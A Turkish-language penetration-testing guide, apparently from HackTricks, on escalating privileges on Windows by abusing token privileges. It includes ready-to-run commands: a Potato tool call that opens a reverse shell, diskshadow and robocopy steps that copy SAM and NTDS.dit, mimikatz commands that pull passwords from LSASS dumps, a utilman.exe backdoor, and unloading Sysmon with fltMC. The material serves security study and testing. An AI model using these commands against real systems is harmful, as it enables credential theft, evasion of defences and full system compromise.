# <span class="translation-source-anchor" id="abusing-tokens"></span>Tokenları Kötüye Kullanma

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>Tokenlar

**Windows Erişim Tokenlarının ne olduğunu bilmiyorsanız** , devam etmeden önce bu sayfayı okuyun:


{{#ref}}
access-tokens.md
{{#endref}}

**Zaten sahip olduğunuz tokenları kötüye kullanarak ayrıcalıklarınızı yükseltebilirsiniz.**

### SeImpersonatePrivilege

Bu ayrıcalık, bir sürecin söz konusu token için bir tanıtıcı edinebildiğinde tokenı taklit etmesine (ancak oluşturamamasına) olanak tanır. Ayrıcalıklı bir token, bir Windows hizmetinin (DCOM) bir istismara karşı NTLM kimlik doğrulaması yapması sağlanarak elde edilebilir, böylece SYSTEM ayrıcalıklarıyla bir süreç yürütülebilir.<sup>[[2]](#references)</sup> Bu temel yöntem, [JuicyPotato](https://github.com/ohpe/juicy-potato) gibi araçlarla kullanılabilir: [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (WinRM'nin devre dışı olmasını gerektirir), [SweetPotato](https://github.com/CCob/SweetPotato) ve [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

Yalnızca döngüsel arayüzde dinleyen bir web uygulaması, düşük ayrıcalıklı bir kullanıcı daha ayrıcalıklı bir kimlikle, kullanıcının belirlediği bir URL'ye istek gönderen kimliği doğrulanmış bir uç noktaya erişebiliyorsa ayrı bir zorlamaya yönelik olasılık sunabilir. Uç noktanın yetkilendirmesini ve URL kısıtlamalarını, giden isteği yapan istemcinin gerçek kimliğini ve kimlik doğrulama davranışını ve bu istemcinin düşük ayrıcalıklı kullanıcının denetimindeki bir dinleyiciye erişip erişemediğini inceleyin. Etkin bir `SeImpersonatePrivilege`, bir IIS dinleyicisi veya tek başına bir URL getirme parametresi, ayrıcalıklı bir tokenın ya da ayrıcalık yükseltme yolunun varlığını kanıtlamaz. Bu incelemeyi pasif tutun; keşif sırasında zorlama istekleri göndermeyin. Microsoft'un [istemci taklidi](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) ve [IIS uygulama havuzu kimliği](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) belgelerine bakın.

Güncel operatör notları:

- **JuicyPotato eski bir araçtır**: Windows 10 1809+/Server 2019+ sürümlerinde, hâlâ erişilebilir olan RPC/COM arayüzüne bağlı olarak **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato** veya **PrintSpoofer** tercih edilebilir.
- **`LOCAL SERVICE`** ya da **`NETWORK SERVICE`** olarak çalışan bir hizmeti ele geçirdiyseniz ve `whoami /priv` çıktısında `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege` olmaksızın bir **filtrelenmiş token** görünüyorsa, önce hesabın **varsayılan ayrıcalık kümesini** (örneğin **FullPowers** ile) geri yükleyin ve ardından potato ailesindeki araçları yeniden deneyin.<sup>[[3]](#references)</sup>
- Bazı yeni çatallar, operatörler için özgün araçlardan daha kullanışlıdır. Örneğin **SigmaPotato** , yansıtma/bellek içi yürütme ve modern Windows uyumluluğu eklerken **PrintNotifyPotato** , PrintNotify COM hizmetini kötüye kullanır ve klasik Spooler yolu devre dışı olduğunda sıklıkla işe yarar.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

Bu, **SeImpersonatePrivilege**'e çok benzer; ayrıcalıklı bir token almak için **aynı yöntemi** kullanır.\
Ardından bu ayrıcalık, yeni/askıya alınmış bir sürece **birincil token atamaya** olanak tanır. Ayrıcalıklı taklit tokenıyla bir birincil token türetebilirsiniz (DuplicateTokenEx).\
Bu belirteçle 'CreateProcessAsUser' kullanarak **yeni bir işlem** oluşturabilir veya bir işlemi askıya alınmış durumda oluşturup **belirteci ayarlayabilirsiniz** (genel olarak, çalışan bir işlemin birincil belirtecini değiştiremezsiniz).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

Bu belirteci etkinleştirdiyseniz, kimlik bilgilerini bilmeden başka herhangi bir kullanıcı için **KERB_S4U_LOGON** kullanarak bir **kimliğine bürünme belirteci** alabilir, belirtece **rastgele bir grup** (yöneticiler) ekleyebilir, belirtecin **bütünlük düzeyini** "**orta**" olarak ayarlayabilir ve bu belirteci **geçerli iş parçacığına** atayabilirsiniz (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Bu ayrıcalık, sistemin herhangi bir dosya için **tüm okuma erişimi denetimini** (yalnızca okuma işlemleriyle sınırlı) vermesini sağlar. Yerel Yönetici hesaplarının kayıt defterindeki **parola karmalarını okumak** için kullanılır. Ardından, karma ile "**psexec**" veya "**wmiexec**" gibi araçlar kullanılabilir (Pass-the-Hash tekniği). Ancak bu teknik iki durumda başarısız olur: Yerel Yönetici hesabı devre dışı bırakıldığında veya uzaktan bağlanan Yerel Yöneticilerin yönetici haklarını kaldıran bir ilke uygulandığında.<sup>[[2]](#references)</sup>\
Uygulamada, yerleşik iş akışları arasında genellikle en güvenilir olanı **VSS + `robocopy /b`** yöntemidir: bir gölge kopya oluşturup kullanıma açın, ardından dosya ACL'lerini atlayan **yedekleme modunda** `SAM`/`SYSTEM` veya `NTDS.dit` dosyasını kopyalayın.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Bu ayrıcalığı şu yöntemle **kötüye kullanabilirsiniz** :

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec) bölümünde **IppSec** 'i takip ederek
- Ya da şu kaynağın **Backup Operators ile ayrıcalıkları yükseltme** bölümünde açıklandığı gibi:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

Bu ayrıcalık, dosyanın Erişim Denetim Listesi'nden (ACL) bağımsız olarak herhangi bir sistem dosyasına **yazma erişimi** sağlar. Bu, **hizmetleri değiştirme**, DLL Hijacking gerçekleştirme ve diğer çeşitli tekniklerin yanı sıra Image File Execution Options aracılığıyla **hata ayıklayıcılar** ayarlama olanağı da dahil olmak üzere ayrıcalık yükseltme için pek çok imkân sunar.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege, özellikle bir kullanıcının belirteklere kimliğine bürünme yeteneğine sahip olduğu durumlarda güçlü ve kullanışlı bir izindir; ancak SeImpersonatePrivilege olmadığında da kullanılabilir. Bu yetenek, aynı kullanıcıyı temsil eden ve bütünlük düzeyi geçerli işlemin bütünlük düzeyini aşmayan bir belirteğe kimliğine bürünebilme olanağına bağlıdır.<sup>[[2]](#references)</sup>

**Önemli Noktalar:**

- **SeImpersonatePrivilege olmadan kimliğe bürünme:** Belirli koşullar altında, EoP için belirteklere kimliğine bürünerek SeCreateTokenPrivilege'den yararlanmak mümkündür.
- **Belirteğe kimliğine bürünme koşulları:** Kimliğe bürünmenin başarılı olması için hedef belirteç aynı kullanıcıya ait olmalı ve kimliğine bürünmeye çalışan işlemin bütünlük düzeyinden düşük veya bu düzeye eşit bir bütünlük düzeyine sahip olmalıdır.
- **Kimliğine bürünme belirteçlerinin oluşturulması ve değiştirilmesi:** Kullanıcılar bir kimliğine bürünme belirteci oluşturabilir ve ayrıcalıklı bir grubun SID'sini (Güvenlik Tanımlayıcısı) ekleyerek belirteci güçlendirebilir.

### SeLoadDriverPrivilege

Bu ayrıcalık, belirli `ImagePath` ve `Type` değerlerine sahip bir kayıt defteri girdisi oluşturarak bir işlemin **aygıt sürücülerini yüklemesine ve kaldırmasına** olanak tanır. `HKLM` (HKEY_LOCAL_MACHINE) üzerine doğrudan yazma erişimi kısıtlı olduğundan, bunun yerine `HKCU` (HKEY_CURRENT_USER) kullanılabilir. Ancak `HKCU` girdisinin çekirdek tarafından sürücü yapılandırması olarak tanınması için belirli bir yol gerekir.<sup>[[2]](#references)</sup>

Günümüzdeki saldırı amaçlı kullanım genellikle **BYOVD** (kendi savunmasız sürücünü getir) yöntemidir: **imzalı ancak savunmasız** bir çekirdek sürücüsü yüklenir ve ardından korumaları devre dışı bırakmak ya da çekirdek kodu yürütmeye geçmek için sürücünün IOCTL'leri kullanılır. Son Windows 11/Server derlemelerinde **Microsoft savunmasız sürücü engelleme listesi** ve/veya **HVCI/Bellek Bütünlüğü** özelliklerinin eski, herkese açık saldırı zincirlerini sık sık bozduğunu unutmayın; bu nedenle klasik `szkg64.sys` tarzı örnekler artık her durumda güvenilir değildir.

Bu yol `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` şeklindedir; `<RID>` geçerli kullanıcının Göreli Tanımlayıcısıdır. `HKCU` içinde bu yolun tamamı oluşturulmalı ve iki değer ayarlanmalıdır:<sup>[[2]](#references)</sup>

- `ImagePath`: yürütülecek ikili dosyanın yolu
- `Type`: `SERVICE_KERNEL_DRIVER` (`0x00000001`) değeriyle.

**İzlenecek Adımlar:**

1. Yazma erişimi kısıtlı olduğundan `HKLM` yerine `HKCU`'ya erişin.
2. `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` yolunu `HKCU` içinde oluşturun; burada `<RID>`, geçerli kullanıcının Göreli Tanımlayıcısını temsil eder.
3. `ImagePath` değerini ikili dosyanın yürütme yolu olarak ayarlayın.
4. `Type` değerini `SERVICE_KERNEL_DRIVER` (`0x00000001`) olarak atayın.

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Bu ayrıcalığı kötüye kullanmanın diğer yolları: [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### <span class="translation-source-anchor" id="setakeownershipprivilege"></span>Sahipliği Alma Ayrıcalığı

Bu, **SeRestorePrivilege**'e benzer. Temel işlevi, bir sürecin **bir nesnenin sahipliğini üstlenmesini** sağlayarak WRITE_OWNER erişim hakları verilmesi yoluyla açık ve isteğe bağlı erişim gereksinimini aşmaktır. Süreç, önce yazma amacıyla hedeflenen kayıt defteri anahtarının sahipliğini güvence altına almayı, ardından yazma işlemlerine izin vermek için DACL'yi değiştirmeyi içerir.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### <span class="translation-source-anchor" id="sedebugprivilege"></span>Hata Ayıklama Ayrıcalığı

Bu ayrıcalık, **diğer süreçlerin hata ayıklanmasına** ve bu süreçlerin belleğinin okunup belleğe yazılmasına olanak tanır. Bu ayrıcalıkla, çoğu antivirüs ve ana bilgisayar saldırı önleme çözümünden kaçabilen çeşitli bellek enjeksiyonu stratejileri kullanılabilir.<sup>[[2]](#references)</sup>

Modern Windows'ta `SeDebugPrivilege` ayrıcalığının genellikle **korumalı olmayan SYSTEM süreçlerini** açmak ve belirteçlerini çoğaltmak için yeterli olduğunu, ancak **LSASS**'e erişebileceğinizi **garanti etmediğini** unutmayın. **RunAsPPL / LSA Koruması** etkinse, `SeDebugPrivilege` bulunsa bile korumasız süreçler LSASS'ı okuyamaz veya LSASS'a kod enjekte edemez. Bu durumda, başka bir PPL dışı SYSTEM sürecinden belirteç çalın veya `procdump`'ın çalışacağını varsaymak yerine PPL atlatma/BYOVD yöntemlerini zincirleyin. `SeDebugPrivilege` + `SeImpersonatePrivilege` kullanarak belirteç kopyalamaya yönelik eksiksiz bir örnek için [bu sayfaya](sedebug-+-seimpersonate-copy-token.md) göz atın.

#### <span class="translation-source-anchor" id="dump-memory"></span>Belleği dökümle

Bir sürecin belleğini **yakalamak** için [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) içindeki [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump)'ı kullanabilirsiniz. Özellikle bu, kullanıcı bir sisteme başarıyla giriş yaptıktan sonra kullanıcı kimlik bilgilerini depolamaktan sorumlu olan **Yerel Güvenlik Yetkilisi Alt Sistem Hizmeti (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** işlemi için geçerli olabilir, bu işlem, kullanıcı bir sisteme başarıyla giriş yaptıktan sonra kullanıcı kimlik bilgilerini depolamaktan sorumludur.

Parolaları elde etmek için bu dökümü daha sonra mimikatz'da yükleyebilirsiniz:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Daha önce kaydedilmiş, okunabilir bir LSASS dökümü, mevcut hesabın korunan canlı işlemi yakalama izni olmadan da kullanılabilir durumda olabilir. Bir döküm dosyasını veya benzer adlı bir arşivi yalnızca ipucu olarak değerlendirin: erişimi ve içeriğini doğrulayın, ardından kurtarılan kimlik bilgilerinin hâlâ geçerli olup olmadığını ve daha yüksek ayrıcalıklı bir bağlam sağlayıp sağlamadığını değerlendirin. Dosya adları tek başına bir arşivin döküm içerdiğini veya içindeki kimlik bilgilerinin yeniden kullanılabileceğini kanıtlamaz.

#### RCE

`NT SYSTEM` kabuğu edinmek istiyorsanız şunları kullanabilirsiniz:

- [**SeDebugPrivilege Açığı (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**SeDebugPrivilege PoC (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (PowerShell betiği)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

Bu hak (Birim bakım görevlerini gerçekleştirme), ayrıcalıklı birim işlemlerini destekleyebilir ancak tek başına ham birim için okunabilir bir tanıtıcıyı veya rastgele dosyalara erişimi garanti etmez. Aygıt ACL'leri, belirteç durumu, Windows sürümü ve istenen işlem yine de önemlidir. İzin verilen bir birim denetimi işlemi bunun yerine dosya sistemi ACL'lerini değiştirebilir; bu, birimin tamamını etkileyebilecek bir değişikliktir. Bir CA ana bilgisayarında sertifika kötüye kullanımı için kullanılabilir özel anahtar materyaline erişim de gerekir; EFS korumalı dosyalar içinse yetkili bir şifre çözme veya kurtarma anahtarı gerekir. Ayrıntılı ön koşulları aşağıda görebilirsiniz.<sup>[[5]](#references)</sup>

Ayrıntılı teknikler ve azaltma yöntemlerine bakın:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Ayrıcalıkları denetle

```
whoami /priv
```

**Devre Dışı olarak görünen belirteçler** genellikle etkinleştirilebilir; bu nedenle hem _Etkin_ hem de _Devre Dışı_ ayrıcalıklarını çoğu zaman kötüye kullanabilirsiniz.

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Tüm belirteçleri etkinleştirme

Devre dışı ayrıcalıklarınız varsa tüm belirteçleri etkinleştirmek için [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) betiğini kullanabilirsiniz:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

Veya bu [**gönderiye**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/) eklenmiş **betiği** kullanabilirsiniz.

## <span class="translation-source-anchor" id="table"></span>Tablo

Tüm belirteç ayrıcalıklarının özet tablosu [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin) adresinde; aşağıdaki özet yalnızca ayrıcalığı kullanarak yönetici oturumu elde etmenin veya hassas dosyaları okumanın doğrudan yollarını listeler.<sup>[[1]](#references)</sup>

| Ayrıcalık                  | Etki      | Araç                    | Yürütme yolu                                                                                                                                                                                                                                                                                                                                     | Açıklamalar                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Yönetici**_ | Üçüncü taraf aracı          | _"Kullanıcının belirteçleri taklit etmesine ve potato.exe, rottenpotato.exe ve juicypotato.exe gibi araçlarla nt system ayrıcalıklarına yükselmesine olanak tanırdı"_                                                                                                                                                                                                      | Güncelleme için [Aurélien Chalot](https://twitter.com/Defte_)'ya teşekkürler. Yakında bunu daha çok tarif tarzında ifade etmeye çalışacağım.                                                                                                                                                                                         |
| **`SeBackup`**             | **Tehdit**  | _**Yerleşik komutlar**_ | Hassas dosyaları `robocopy /b` veya SeBackup uyumlu özel kopyalama yardımcılarıyla okuyun.                                                                                                                                                                                                                                                                 | <p>- `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit` ve bazen `%WINDIR%\MEMORY.DMP` için idealdir.<br><br>- `robocopy` kullanışlıdır, ancak özel SeBackup cmdlet'leri/API'leri kilitli veya açık dosyalarda genellikle daha esnektir.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Yönetici**_ | Üçüncü taraf aracı          | `NtCreateToken` ile yerel yönetici hakları da dâhil olmak üzere istenen bir belirteç oluşturun.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Yönetici**_ | **PowerShell**          | **PPL olmayan** bir SYSTEM belirtecini çoğaltın veya korumasız bir işlemden bellek dökümü alın.                                                                                                                                                                                                                                                                 | <p>RunAsPPL/LSA Koruması etkinse LSASS dökümü almak genellikle engellenir.</p><p>Betik [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1) adresinde bulunabilir.</p>                                                                                                               |
| **`SeImpersonate`**        | _**Yönetici**_ | Üçüncü taraf aracı          | SYSTEM oturumu başlatmak için **Potato ailesini** / adlandırılmış kanal taklidini kullanın (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato` vb.).                                                                                                                                                                                    | <p>IIS APPPOOL, MSSQL, zamanlanmış görevler gibi hizmet hesaplarından veya `SeImpersonatePrivilege` ayrıcalığına zaten sahip olan herhangi bir bağlamdan yararlanmak en pratiktir.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Yönetici**_ | Üçüncü taraf aracı          | <p>1. İmzalı ancak güvenlik açığı bulunan bir çekirdek sürücüsü yükleyin (BYOVD)<br>2. Çekirdekte okuma/yazma erişimi elde etmek, güvenlik araçlarını devre dışı bırakmak veya SYSTEM yetkilerine yükselmek için sürücünün IOCTL’lerini kullanın<br><br>Alternatif olarak bu ayrıcalık, güvenlikle ilgili sürücüleri <code>fltMC</code> yerleşik komutuyla kaldırmak için kullanılabilir; ör. <code>fltMC sysmondrv</code></p>                     | <p> <code>szkg64.sys</code> gibi eski ve herkese açık sürücüler, güvenlik açığı bulunan sürücüler engelleme listesi / HVCI nedeniyle modern Windows sürümlerinde giderek daha fazla engelleniyor.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Yönetici**_ | **PowerShell**          | <p>1. SeRestore ayrıcalığı etkin durumdayken PowerShell/ISE’yi başlatın.<br>2. Ayrıcalığı <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>) ile etkinleştirin.<br>3. utilman.exe dosyasını utilman.old olarak yeniden adlandırın<br>4. cmd.exe dosyasını utilman.exe olarak yeniden adlandırın<br>5. Konsolu kilitleyin ve Win+U tuşlarına basın</p> | <p>Saldırı bazı antivirüs yazılımları tarafından tespit edilebilir.</p><p>Alternatif yöntem, aynı ayrıcalığı kullanarak "Program Files" içinde depolanan hizmet ikili dosyalarını değiştirmeye dayanır</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Yönetici**_ | _**Yerleşik komutlar**_ | <p>1. <code>takeown.exe /f "%windir%\system32"</code><br>2. <code>icacls.exe "%windir%\system32" /grant "%username%":F</code><br>3. cmd.exe dosyasını utilman.exe olarak yeniden adlandırın<br>4. Konsolu kilitleyin ve Win+U tuşlarına basın</p>                                                                                                                                       | <p>Saldırı bazı antivirüs yazılımları tarafından tespit edilebilir.</p><p>Alternatif yöntem, aynı ayrıcalığı kullanarak "Program Files" içinde depolanan hizmet ikili dosyalarını değiştirmeye dayanır.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Yönetici**_ | Üçüncü taraf aracı          | <p>Yerel yönetici haklarını içerecek şekilde belirteçleri değiştirin. SeImpersonate gerekebilir.</p><p>Doğrulanması gerekiyor.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [gtworek/Priv2Admin - Windows ayrıcalıklarından yönetici yetkilerine giden istismar yolları](https://github.com/gtworek/Priv2Admin)
- [2] [LPE için belirteç ayrıcalıklarını kötüye kullanma](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – Ayrıcalıklarımı Geri Ver! Lütfen?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (`/b` yedekleme modu, dosya/klasör ACL denetimlerini atlar)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – Birim bakım görevlerini gerçekleştirme (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → CA anahtarının dışarı aktarılması → Golden Certificate)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
